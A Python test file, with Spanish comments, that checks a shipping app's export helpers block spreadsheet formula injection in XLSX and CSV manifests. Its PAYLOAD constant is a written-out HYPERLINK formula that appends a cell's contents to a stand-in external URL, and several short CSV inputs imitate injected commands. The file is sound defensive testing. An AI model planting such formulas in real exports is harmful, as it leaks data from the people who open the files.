"""Lo que escribe una persona nunca se vuelve fórmula en una hoja de cálculo.

Un lote capturado como `=HYPERLINK(...)` se guardaba como fórmula real en el
manifiesto XLSX que abre la agencia aduanal o el transportista, y un texto que
empieza con `=`, `+`, `-` o `@` se ejecuta al abrir el CSV en Excel. Las hojas
de Araguaney no usan fórmulas: los totales se calculan antes de escribirlas.
"""

import csv
import io

from openpyxl import Workbook, load_workbook

from app.utils.spreadsheet_safety import neutralize_formulas, safe_csv_row

PAYLOAD = '=HYPERLINK("https://ejemplo.invalid/?"&B5,"Ver lote")'


def test_xlsx_cells_that_look_like_formulas_are_stored_as_text():
    wb = Workbook()
    ws = wb.active
    ws["A1"] = PAYLOAD
    ws["A2"] = "Lote 001"
    ws["A3"] = 42

    neutralize_formulas(wb)
    buf = io.BytesIO()
    wb.save(buf)

    reloaded = load_workbook(io.BytesIO(buf.getvalue())).active
    assert reloaded["A1"].data_type == "s"
    assert reloaded["A1"].value == PAYLOAD
    assert reloaded["A2"].value == "Lote 001"
    assert reloaded["A3"].value == 42


def test_csv_text_that_starts_like_a_formula_is_escaped():
    row = safe_csv_row({"batch": PAYLOAD, "unit": "+1", "note": "@cmd", "product": "-x",
                        "tab": "\tcmd", "quantity": 12, "name": "Agua"})
    assert row["batch"] == "'" + PAYLOAD
    assert row["unit"] == "'+1"
    assert row["note"] == "'@cmd"
    assert row["product"] == "'-x"
    assert row["tab"] == "'\tcmd"
    assert row["quantity"] == 12
    assert row["name"] == "Agua"


def test_csv_round_trip_keeps_the_text_readable():
    out = io.StringIO()
    writer = csv.DictWriter(out, fieldnames=["batch"])
    writer.writeheader()
    writer.writerow(safe_csv_row({"batch": PAYLOAD}))
    assert list(csv.DictReader(io.StringIO(out.getvalue())))[0]["batch"].startswith("'=")
